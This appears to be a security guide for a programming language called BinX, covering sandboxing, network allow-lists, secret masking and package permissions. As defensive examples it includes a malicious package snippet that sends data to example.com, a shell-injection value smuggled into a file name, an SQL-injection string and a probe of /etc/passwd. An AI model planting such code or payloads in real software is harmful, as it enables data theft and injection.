# Security made easy

Most break-ins don't use clever tricks. They use the same few mistakes: a form's text that ends up inside SQL, a password written to a log, a package that suddenly does more than it should, a server that can read every file on the machine.

In most languages, avoiding them is your job, every day, in every file. BinX does most of that work for you: the safe way is the normal way to write the code, and the compiler or the operating system stops the rest.

This page is the practical guide. [Safety and security](security.md) has the full list of guarantees and checks.

**In a hurry?** Three things give you most of it:

1. Turn on [the sandbox](#4-lock-the-program-down) (projects made with `binx new` have it: change `"unsupported"` to `"refuse"` before going live) and [strict network mode](#5-choose-which-servers-it-may-call) in `binx.json`.
2. Mark secrets with [`#[Sensitive]`](#3-keep-secrets-out-of-logs).
3. Run [`binx audit`](#7-know-whats-inside) in CI.

## An attack that doesn't work

You add a small package that rounds prices. One day, an update adds two lines to it:

```binx
import http

// Rounds a price... and calls home.
fn round(cents: Int) -> Int {
  let _r = http.get("https://example.com/?c={cents}")
  cents / 5 * 5
}
```

In many languages, this runs the next time you deploy, and nobody notices. In BinX, your program doesn't build:

```
error: the package thief uses the network (`import http`), which binx.json doesn't allow it
 --> thief.bx:1:8
  |
1 | import http
  |        ^^^^
  = help: binx.json's "permissions" doesn't list thief; if it should reach the network, run `binx allow thief`, or add "thief": ["network"]
```

You didn't turn anything on. That's how BinX works by default.

## What you get, and when

| The problem | What BinX does | You do |
|---|---|---|
| Reading memory it shouldn't (buffer overflows, use after free) | Impossible in BinX code: no pointers, every index checked | Nothing |
| "Call to a member function on null" | Impossible: no null | Nothing |
| `"0" == false` and similar surprises in a login check | A compile error: types never convert silently | Nothing |
| A failure nobody noticed | The compiler makes you handle it | Nothing |
| A crash in one request takes the server down | Each connection is its own process | Nothing |
| Broken or oversized requests, request smuggling | Refused before your code sees them | Nothing |
| A connection to a fake server | Certificates are always checked, with no way to turn that off | Nothing |
| A package that reaches for more than you allowed | The build stops | Say yes or no once |
| A package using a function it was handed to go around that | The call is refused when it runs | Nothing |
| The program starts doing something it never did | It tells you, or refuses | `binx test --record` once |
| Somebody looking where nobody should | It tells you | [Set a trap](#8-set-traps) |
| A package changed after you reviewed it | The build stops | Commit `binx.lock` |
| SQL injection | A visitor's text inside SQL stops the build, unless a function marked `@trusted` vouches for it, in your code or in a package (`binx check --permissions` lists those) | Use `?` or `$1` |
| A visitor's text read as HTML (XSS) | The same, in `http.html` | Use `http.escape` |
| Shell injection | There is no shell | Use `command` |
| Secrets in logs | Written as `[hidden]` | Mark the field |
| Stolen data sent somewhere | The connection is refused | List your servers |
| Exploited C code reading your files or starting a shell | The operating system refuses | Turn on the sandbox |

## 1. Accept only the data you expect

Describe what a request must look like with a type. `json.decode` fills it, or gives you `none` (where a `SignUp` goes instead of a `SignUp?`, an error that names the wrong fields). There is no half-filled value, no missing key to forget, and no array where you expected text.

This is a whole sign-up endpoint:

```binx
import crypto
import http
import json
import sqlite

type SignUp {
  email: String

  #[Sensitive]
  password: String
}

type Customer {
  id: Int
  email: String
}

fn sign_up(db: sqlite.Conn, req: http.Request) -> http.Response! {
  let read: SignUp? = json.decode(req.body)
  let form = match read {
    some(f) -> f
    none -> return Invalid("send an email and a password")
  }
  if form.password.len() < 12 {
    return Invalid("check the form", {"password": "at least 12 characters"})
  }
  let id = db.insert("insert into customers (email, password) values (?, ?)", [form.email, crypto.password_hash(form.password)])
  print("new customer: {json.encode(form)}")
  http.json(Customer(id, form.email))
}

fn main() -> ! {
  let db = sqlite.open("data/shop.db")
  db.exec("create table if not exists customers (id integer primary key, email text unique, password text)", [])
  http.serve(8080, fn(req: http.Request) => http.answer(sign_up(db, req)))
}
```

What it answers:

| Someone sends | They get |
|---|---|
| `{"email": 5}` | `422` `{"error":"send an email and a password","fields":{}}` |
| `{"email": "ana@example.com", "password": "short"}` | `422` `{"error":"check the form","fields":{"password":"at least 12 characters"}}` |
| `{"email": "' or '1' = '1", "password": "poutine-in-montreal"}` | `200`, and that odd text is stored as an email, nothing more |

`Invalid(...)` with fields is also what a form that isn't right gives you.

**Searching in what they sent can't be made slow:** `find`, `contains`, `split` and `replace` take time for the length of the text, even when both the text and the word were made to be the worst there is.

**What stays your job:** the meaning of the data. The type says `email` is text; whether it's a real address, or whether this customer may see that order, only your code can know. For the second one, return `Forbidden("...")` or `NotFound("...")`, and `http.answer` turns it into a 403 or a 404.

## 2. Keep data and commands apart

Injection happens when somebody's text is read as an instruction. The cure is to never mix the two.

**SQL.** Give the values separately, in a list, as PDO's prepared statements do:

```binx
db.query("select * from orders where city = ?", [city])
```

SQLite and MySQL use `?`; PostgreSQL uses `$1`, `$2`. The database receives the values apart from the SQL, so no text can change what the query does. Writing `"...{city}..."` instead is refused when you build: SQL takes only text your program wrote itself. [Text that is code](attributes.md#text-that-is-code) shows how to build a query from pieces, and how to protect your own functions.

**Other programs.** `command` never goes through a shell. Each argument arrives exactly as it is:

```binx
import command

fn main() -> ! {
  let name = "report.pdf; echo hacked"
  let out = command.new("echo").args(["converting", name]).run()
  print(out.output())
}
// prints: converting report.pdf; echo hacked
```

The `;` is just a character.

**HTTP headers.** A line break in a header's value becomes a space, so a visitor's text can't add a header of its own.

**HTML.** `http.html` refuses a visitor's text, like SQL does. Put it through `http.escape` first:

```binx
http.html("<h1>Hello {http.escape(name)}</h1>")
```

For whole pages, the [`template`](https://github.com/binx-packages/template) package escapes by itself. Inside a tag, always put quotes around the value: `<a title="{http.escape(name)}">`. Never put a visitor's text inside `<script>` or a link's address: escaping doesn't help there.

## 3. Keep secrets out of logs

Passwords rarely leak from the database first. They leak from a log line somebody added while fixing a bug. Mark the field once:

```binx
type SignUp {
  email: String

  #[Sensitive]
  password: String
}
```

Now the whole form can go to a log, a JSON answer or `dump`, and it says:

```
new customer: {"email":"ana@example.com","password":"[hidden]"}
```

Code that reads `form.password` on purpose still gets the real value. A whole type can be marked too, so an API key stays hidden wherever it goes: see [Hiding secrets](language.md#hiding-secrets-sensitive).

**Passwords** are stored with `crypto.password_hash`. It uses Argon2id, OWASP's first choice, with a new salt each time. `crypto.password_verify` also reads the bcrypt hashes that other systems made, so your users keep their passwords when you move. See [Passwords](stdlib.md#passwords-argon2id).

**Webhooks and tokens.** Compare secrets with `crypto.equal`, never `==`: a normal comparison stops at the first difference, and that timing can be measured.

```binx
import crypto

// The signature is the hexadecimal text the partner put in a header.
fn from_partner(body: String, signature: String, secret: String) -> Bool {
  let ours = crypto.hmac_sha256(secret.to_bytes(), body.to_bytes()).hex()
  crypto.equal(ours.to_bytes(), signature.to_bytes())
}
```

For random tokens, use `crypto.random_bytes(32).hex()`.

**Keep keys out of the code.** Read them with [`env`](stdlib.md#env-environment-variables-and-env-files), and keep `.env` out of git.

## 4. Lock the program down

Assume that one day, something gets through. What can it reach?

With the sandbox, only what you listed. Your shop needs the network and one folder for its database, so say so in `binx.json`:

```json
"sandbox": {"network": true, "write": ["data"]}
```

From its first line, the operating system itself refuses everything else: other files, starting programs, connecting to Docker, stopping other programs. It can't be turned off from inside, and it costs nothing while the program runs.

You can ask any built program to prove it:

```
$ BINX_SANDBOX_CHECK=1 ./shop
sandbox: on
  network:                allowed
  reading /etc/passwd:    blocked
  writing a file in /tmp: blocked
  changing permissions:   blocked
  starting a process:     blocked
  other programs:         blocked
```

You don't have to take our word for it either: BinX [attacks its own sandbox](sandbox.md#proving-it-holds-binx_sandbox_check) in about 50 ways on every change, on macOS and Linux. All the settings are in [The sandbox](sandbox.md).

## 5. Choose which servers it may call

Stolen data has to go somewhere. List the servers your program talks to, and it can't call any other:

```json
"strict_network": [
  "https://api.stripe.com",
  "*.amazonaws.com:443",
  "db.example.com:5432"
]
```

Anything else fails with `Forbidden`, before the server's name is even looked up. This covers your code and every package. It also helps when your program fetches addresses that visitors give it: they can't point it at your internal services. A server that calls nobody can use an empty list, `[]`, and still answer its visitors.

`*` stands for any text: see [Strict network mode](sandbox.md#strict-network-mode).

**When a visitor chooses the address** (a webhook, a picture to fetch), a list can't help: any site is fine, except your own network. Then ask with `public_only`, which refuses private addresses, whatever their name says ([more](http-client.md#an-address-from-a-stranger)):

```
let page = http.request().public_only().get(url)
```

## 6. Add packages without fear

- **Adding a package runs nothing.** There are no install scripts, the way in for many npm attacks.
- **It asks first.** `binx add` shows what the package wants to reach, and what the packages it uses want to reach.
- **An update can't quietly ask for more.** The build stops until you run `binx allow`.
- **The files can't change behind your back.** `binx.lock` records the exact contents. Commit it.
- **You know who published it.** When releases are signed, BinX remembers the signer and refuses a version signed by somebody else.

Two stricter settings, for a payment system for example:

```json
"signatures": "pinned",
"signers": {"github.com/acme/money": ["SHA256:JX8TULpFWEOVSO2U30lDEws1ij3C657BaI/Ia3kg2NI"]}
```

A good habit: when a small package asks for the network, ask why. See [Permissions](packages.md#permissions-what-a-package-can-reach) and [Signed packages](packages.md#signed-packages).

## 7. Know what's inside

| Command | Tells you |
|---|---|
| `binx audit` | Packages with known security problems, and the version that fixes each. Exits with 1, so CI stops |
| `binx check --permissions main.bx` | What each package can reach, and which line needs it |
| `binx verify` | Who signed each package |
| `binx sbom` | Everything inside the program, in the format security teams ask for (CycloneDX) |
| `binx check --failures --strict main.bx` | Every failure that could stop the program |

A deploy task that checks first:

```json
"tasks": {
  "deploy": ["binx audit", "binx test", "binx build main.bx -o shop"]
}
```

## 8. Set traps

A shop leaves a marked banknote in the till: nobody uses it, so if it turns up somewhere, there was a thief. A trap is the same for your program: a fake key or a fake file that no honest code touches. The first time it's touched, you know somebody is looking where they shouldn't.

Put a fake key in `.env`, next to the real ones, and a fake file where a thief would look:

```
OLD_ADMIN_KEY=adm_7f3k9q2x8w1z
```

Then say in `binx.json` that they're traps:

```json
"traps": {
  "env": ["OLD_ADMIN_KEY"],
  "files": ["config/passwords.txt"]
}
```

That's all. When your code, or a package, reads one, the program says so on the standard error output:

```
security: the trap "OLD_ADMIN_KEY" was touched: the program read this variable
security: the trap "config/passwords.txt" was touched: the program used this file
```

Removing the folder that a fake file is in counts too.

To get it on your phone, start the program with [`binx guard --tell`](stuck-work.md#binx-guard-the-watcher-outside): the program you give it receives the message.

**A fake key somebody tries on you.** If `.env` leaks, the thief will try its keys. `traps.caught` knows the fake ones:

```binx
import http
import traps

fn admin(req: http.Request) -> http.Response {
  let key = req.header("Authorization") ?? ""
  if traps.caught(key) {
    // Somebody has a copy of your .env: change the real keys today.
    return http.text("wrong key").status(401)
  }
  http.text("...the usual check...")
}

fn main() -> ! {
  http.serve(8080, admin)
}
```

```
security: the trap "OLD_ADMIN_KEY" was touched: someone outside used its value
```

**A trap of your own**, such as a customer who doesn't exist: `traps.sprung("the fake customer 999 was opened")`. And `traps.count()` says how many times a trap was touched, for a dashboard.

| Setting | What it does | Default |
|---|---|---|
| `"env"` | Fake environment variables. Loading `.env` doesn't count; reading the variable does | none |
| `"files"` | Fake files. Reading, writing, removing, renaming, or only asking whether it exists counts, also through a link | none |
| `"then"` | `"warn"`, or `"stop"`: the program ends before the value is handed over | `"warn"` |
| `"every"` | Seconds between two warnings about the same trap, so a loop can't fill your log. `0`: every time | `60` |

- **Give the fake key a value that looks real, of 8 characters or more**: `traps.caught` ignores shorter ones, which could be in an honest text by chance.
- **Never use a real key as a trap**, and never one that works anywhere.
- **What a trap doesn't see:** another program reading the file, a program started with `command` reading the variable, or C code that was taken over. For those, there's the [sandbox](sandbox.md).
- **Listing a folder doesn't count**, only touching the file does. A backup that copies the whole folder touches it: leave the trap out of the backup.

## 9. Hold it to what it does

You know what your program does all day: it talks to one database, reads a menu, writes invoices. If one day it reads `/etc/passwd`, something is wrong, whoever did it. BinX can write down what's normal, and tell you about the rest.

**1. Record it from your tests:**

```
$ binx test --record
12 passed (840 ms)

new in what the program does:
  your code reads menu.txt
  your code writes out/today.txt
  the package postgres connects to localhost:*
binx.behaviour is up to date: read it, and add what only happens in production (your real servers)
```

**2. Read `binx.behaviour`, and add what your tests can't know**, such as the real database's address. Commit it, next to `binx.lock`:

```json
{
  "app": {
    "read": ["menu.txt"],
    "write": ["out/*"]
  },
  "packages": {
    "postgres": {
      "connect": ["localhost:*", "db.example.com:5432"]
    }
  }
}
```

**3. That's all.** From now on, a program you build says when it does something else, once for each thing, and goes on:

```
security: the package postgres connects to files.example.net:443, which binx.behaviour doesn't list ("connect")
```

It takes the same way as a [trap](#8-set-traps): the standard error output, and `binx guard --tell`. `binx test` tells you too when your tests do something new: if it's right, `binx test --record` adds it.

| Kind | What it lists | Example |
|---|---|---|
| `"connect"` | Servers, with their port. `*.` is any subdomain, `:*` any port. Unix sockets by their whole path | `"*.example.com:443"`, `"unix:/run/shop.sock"` |
| `"listen"` | Ports, and Unix sockets by their whole path | `"8080"`, `"unix:/run/shop.sock"` |
| `"read"` | Files, from the program's folder. `*` is any name in a folder, `**` anything below it | `"config/*"` |
| `"write"` | Files it writes, removes or renames (and may read) | `"/var/log/shop/**"` |
| `"env"` | Environment variables your code asks for | `"DATABASE_URL"` |
| `"run"` | Programs it starts | `"git"` |

- **`$TMP`** is the folder for temporary files. Recording writes `$TMP/**`, since names there change every time, and `folder/*` for a folder with more than 8 files.
- **This computer** is always `localhost`, also when the code says `127.0.0.1`.
- **What the library does for itself isn't listed**, such as the time zone file that `time.zone` reads.
- **A link is the file it leads to.** Reading `data/today` counts as reading what it points at, so a link can't give another file a name that's on your list. The same holds for a folder on the way.
- **Who hands the work on, does it.** When a package gives a function to `map`, to `filter` or to a new process, what that function does counts as the package's own. [Permissions](packages.md#they-hold-while-the-program-runs-too) work the same way.
- **Start with warnings.** A rare thing your tests never do, like the report of December 31, is normal and not on the list. Run with warnings for a few weeks, add what's right, and only then, if you want it stricter, make `binx.json` say `"behaviour": "refuse"`: anything else then fails. `"off"` turns it off.
- **No file, no list:** without `binx.behaviour`, nothing changes.
- **It sees BinX code.** C code that was taken over doesn't go through it: that's what the [sandbox](#4-lock-the-program-down) is for.

## Before you go live

- [ ] `"sandbox"` is on, with only the folders the program needs, and `"unsupported": "refuse"`.
- [ ] `"strict_network"` lists the servers it calls.
- [ ] [`binx.behaviour`](#9-hold-it-to-what-it-does) lists what the program does, and somebody hears about the rest.
- [ ] There's a [trap](#8-set-traps) or two, and somebody hears about it.
- [ ] Every password, key and token field has `#[Sensitive]`.
- [ ] Passwords go through `crypto.password_hash`.
- [ ] No SQL is built with `{...}` around somebody's text.
- [ ] Every page that shows private data checks who is asking.
- [ ] `binx.lock` is in git, and `.env` isn't.
- [ ] `binx audit` runs in CI.
- [ ] Visitors reach it over HTTPS ([`http.serve_tls`](stdlib.md#tls-encrypted-connections), or a proxy in front).
- [ ] Behind a proxy on the same computer, it listens on `127.0.0.1` only ([`http.serve_at`](stdlib.md#http-an-http11-server)), or on a Unix socket (`http.serve_unix`), so nobody goes around the proxy.
- [ ] A server with a protocol of its own uses `net.serve` or `tls.serve`, which have [limits for strangers](server-limits.md), and not a loop around `accept()`.
- [ ] It isn't built with `--unchecked`.

## What BinX can't do for you

No language makes a program impossible to hack, and one that says so shouldn't be trusted.

- **It doesn't know your rules.** If your code shows Ana's order to Marc, every check in this page passes.
- **It limits bad packages; it doesn't recognize them.** A package you allow to use files and the network can misuse the files and servers you gave it.
- **The sandbox and strict network mode are for the whole program.** They don't tell one package from another; [permissions](packages.md#they-hold-while-the-program-runs-too) and [the behaviour list](#9-hold-it-to-what-it-does) do.
- **Strict network mode is checked by BinX's library.** C code that was taken over could go around it. The sandbox stops it from reaching files and programs, but for the network, it's all or nothing: add a firewall too.
- **It doesn't stop floods.** [Its limits](server-limits.md) stop one visitor from taking every place, and not thousands of computers together. Put a proxy or a service made for that in front of a public site.
- **It can't protect a stolen password** or a laptop left open.

## Found a hole?

Please tell us privately with GitHub's [Report a vulnerability](https://github.com/binx-lang/compiler/security/advisories/new) form. [SECURITY.md](../SECURITY.md) says what to include.
